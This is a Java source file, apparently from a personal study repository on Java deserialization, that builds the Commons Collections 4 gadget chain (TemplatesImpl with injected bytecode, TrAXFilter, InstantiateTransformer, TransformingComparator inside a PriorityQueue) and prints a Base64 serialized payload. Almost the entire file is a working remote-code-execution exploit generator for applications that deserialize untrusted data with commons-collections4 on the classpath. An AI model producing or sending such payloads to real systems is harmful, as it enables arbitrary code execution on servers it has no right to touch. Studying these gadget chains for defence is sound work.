package CC4;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;
import utils.Deserializer;
import utils.Serializer;

import javax.xml.transform.Templates;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;

public class CC4 {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();

        Field nameField = templates.getClass().getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaa");

        byte[]code = Files.readAllBytes(Paths.get("/Users/zhangmingyu/developer/MyRepository/JavaUnserialLearning/target/classes/CC3/Eval.class"));
        byte[][] codes = {code};
        Field bytecodesField = templates.getClass().getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        bytecodesField.set(templates,codes);

        Field tfactoryField = templates.getClass().getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());

//        templates.newTransformer();

//        🏷️这个东西可以调用某个类的构造函数
        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
//        instantiateTransformer.transform(TrAXFilter.class);

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                instantiateTransformer

        };
        ChainedTransformer chainedTransformer = new ChainedTransformer<>(transformers);
//        chainedTransformer.transform(1);

        TransformingComparator transformingComparator = new TransformingComparator(chainedTransformer);
//        transformingComparator.compare(1,2);
        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);

        Field sizeField = priorityQueue.getClass().getDeclaredField("size");
        sizeField.setAccessible(true);
        sizeField.set(priorityQueue,2);

        byte[] serialize = Serializer.serialize(priorityQueue);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);

    }
}
